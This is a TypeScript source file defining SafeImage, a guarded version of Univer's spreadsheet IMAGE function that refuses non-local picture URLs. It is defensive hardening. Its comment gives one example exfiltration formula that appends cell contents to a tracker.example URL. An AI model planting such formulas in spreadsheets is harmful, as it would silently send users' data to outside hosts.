import type { BaseFunction, BaseValueObject } from '@univerjs/engine-formula'
import { ErrorType, ErrorValueObject } from '@univerjs/engine-formula'
import { isLocalPictureUrl } from '../security/urls'
import { builtin } from './builtin'

/**
 * IMAGE(source, …) limited to pictures the app already has: `data:` images,
 * blobs, and files on the app's own origin. Univer's IMAGE hands any URL to
 * the grid, which loads it with `new Image().src`, so a workbook could call
 * =IMAGE("https://tracker.example/?d="&A1) and send its cells (and the time and
 * place it was opened) to anyone, as soon as it recalculates. Other addresses
 * give #VALUE! (Excel shows #BLOCKED! when it will not fetch a picture; the
 * engine has no such error). The page's CSP blocks such loads as well
 * (server/csp.mjs).
 */
interface ImageStep {
  _handleSingleObject(source: BaseValueObject, ...rest: Array<BaseValueObject | undefined>): BaseValueObject
}
/** Univer's IMAGE, with its per-cell step (protected in Univer, so declared here) visible to the subclass. */
const UniverImage = builtin('IMAGE') as unknown as new (...args: ConstructorParameters<typeof BaseFunction>) => BaseFunction & ImageStep

export class SafeImage extends UniverImage {
  // Univer's per-cell step: refuse the source before it becomes an image result.
  override _handleSingleObject(source: BaseValueObject, ...rest: Array<BaseValueObject | undefined>): BaseValueObject {
    if (source.isString() && !isLocalPictureUrl(String(source.getValue()))) return ErrorValueObject.create(ErrorType.VALUE)
    return super._handleSingleObject(source, ...rest)
  }
}
